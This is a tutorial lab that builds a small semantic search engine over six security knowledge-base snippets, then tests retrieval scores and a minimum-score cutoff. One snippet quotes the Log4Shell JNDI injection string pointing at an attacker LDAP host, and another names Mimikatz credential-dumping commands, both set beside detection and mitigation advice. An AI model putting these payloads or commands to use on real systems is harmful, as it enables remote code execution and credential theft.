# Lab: Semantic Search

You build a small search engine over six security documents, test it with three questions, and then teach it to say "nothing found". It uses the same model as the lab before, so there is nothing new to download.

## Step 1: Add the first three documents

Create the file `03_semantic_search.py` in the folder of this lab. Only `text` will be encoded. `title` and `id` come back with each result.

```python
import numpy as np
from sklearn.metrics.pairwise import cosine_similarity
from sentence_transformers import SentenceTransformer

KB = [
    {"id": "log4shell", "title": "CVE-2021-44228 Log4Shell", "text": (
        "Critical RCE in Apache Log4j2. Attack vector: inject "
        "${jndi:ldap://attacker/x} into any logged field. No authentication "
        "required. Remediation: upgrade to 2.17.1+. Detection: outbound LDAP from "
        "app servers, jndi patterns in HTTP headers and User-Agent.")},
    {"id": "mimikatz", "title": "Mimikatz Credential Theft", "text": (
        "Extracts plaintext passwords and NTLM hashes from Windows LSASS memory. "
        "Techniques: sekurlsa::logonpasswords, lsadump::dcsync, Golden Ticket "
        "attacks. Detection: LSASS memory access by non-system processes (Sysmon "
        "Event 10). Mitigations: Credential Guard, disable WDigest, Protected "
        "Users group.")},
    {"id": "ransomware_response", "title": "Ransomware Incident Response Playbook",
     "text": (
        "Phase 1 (0-30 min): Confirm indicators, identify Patient Zero, assess "
        "blast radius. Phase 2: Isolate via VLAN, do NOT shutdown. Disable "
        "accounts, block C2 at perimeter. Phase 3: Remove persistence, reset all "
        "credentials, patch initial access vector. Phase 4: Restore from clean "
        "backups, prioritise critical systems, monitor for re-infection.")},
]
```

## Step 2: Add the other three

```python
KB += [
    {"id": "lateral_movement", "title": "Lateral Movement Detection", "text": (
        "Detect lateral movement with: SMB authentication anomalies (Event 4624 "
        "type 3), unusual RDP connections, PsExec or WMI remote execution, "
        "Pass-the-Hash indicators. Baseline normal admin behaviour first. Alert "
        "on admin tools appearing on non-admin hosts.")},
    {"id": "phishing", "title": "Phishing Email Analysis", "text": (
        "Identify phishing by checking: SPF/DKIM/DMARC alignment, sender domain "
        "age, URL redirect chains, attachment hashes against VirusTotal. "
        "Spear-phishing uses OSINT from LinkedIn and social media to target "
        "specific individuals.")},
    {"id": "network_segmentation", "title": "Network Segmentation for Defence",
     "text": (
        "Segment networks to limit blast radius: DMZ for internet-facing "
        "services, separate VLAN for OT/ICS systems, isolated network for domain "
        "controllers. Implement zero-trust: verify every request, assume breach "
        "mentality. Microsegmentation with host-based firewall rules prevents "
        "lateral movement.")},
]
```

## Step 3: Build the index

Encode all texts once. Every search will reuse these vectors. The lab keeps them in memory and builds them again at each start; a real system saves them.

```python
model = SentenceTransformer("all-MiniLM-L6-v2")
doc_embeddings = model.encode([doc["text"] for doc in KB])
print(f"Indexed {len(KB)} documents. Shape: {doc_embeddings.shape}")
```

```text
Indexed 6 documents. Shape: (6, 384)
```

## Step 4: Write the search

Encode the question, score all documents and keep the best `top_k`. The parameter `min_score` drops weak results. `np.argsort` sorts from low to high, so `[::-1]` turns the order round.

```python
def search(query, top_k=3, min_score=0.0):
    scores = cosine_similarity(model.encode([query]), doc_embeddings)[0]
    best = np.argsort(scores)[::-1][:top_k]
    return [(float(scores[i]), KB[i]) for i in best if scores[i] >= min_score]
```

## Step 5: Ask three questions

Run the three questions and check whether the right document comes first, and by how much:

```python
for query in [
    "how do I detect mimikatz credential dumping?",
    "what should I do when ransomware hits?",
    "how to prevent attackers from moving between systems?",
]:
    print(f"\nQuery: {query}")
    for score, doc in search(query):
        print(f"  {score:.4f} | {doc['title']}")
```

```text
Query: how do I detect mimikatz credential dumping?
  0.4056 | Mimikatz Credential Theft
  0.3625 | Lateral Movement Detection
  0.2496 | CVE-2021-44228 Log4Shell

Query: what should I do when ransomware hits?
  0.2254 | Ransomware Incident Response Playbook
  0.2215 | Phishing Email Analysis
  0.1662 | Mimikatz Credential Theft

Query: how to prevent attackers from moving between systems?
  0.3891 | Network Segmentation for Defence
  0.2431 | Lateral Movement Detection
  0.2054 | Mimikatz Credential Theft
```

The right document is first every time, but the playbook wins by only 0.004. Its text never says "ransomware". Encode `doc["title"] + ". " + doc["text"]` in step 3 and it scores 0.6208.

## Step 6: Set a minimum score (bonus)

The third question here has nothing to do with security. Try two limits:

```python
for min_score in (0.4, 0.2):
    for query in [
        "what is network segmentation?",
        "what should I do when ransomware hits?",
        "best pizza restaurants nearby",
    ]:
        print(f"\nQuery: {query} (minimum {min_score})")
        for score, doc in search(query, top_k=6, min_score=min_score):
            print(f"  {score:.4f} | {doc['title']}")
```

Your output should match this table:

| Question | Minimum 0.4 | Minimum 0.2 |
|:--|:--|:--|
| Network segmentation | right document (0.4338) | right document (0.4338) |
| Ransomware | nothing | playbook (0.2254), phishing (0.2215) |
| Pizza | nothing | nothing |

At 0.4 the ransomware question gets no answer, although the playbook is there. At 0.2 it comes back, and the pizza question still returns nothing.

## Check your work

Compare your file with [solution_semantic_search.py](solution_semantic_search.py). It prints the same scores and asks one extra test question. The last digit of a score can differ on another computer.
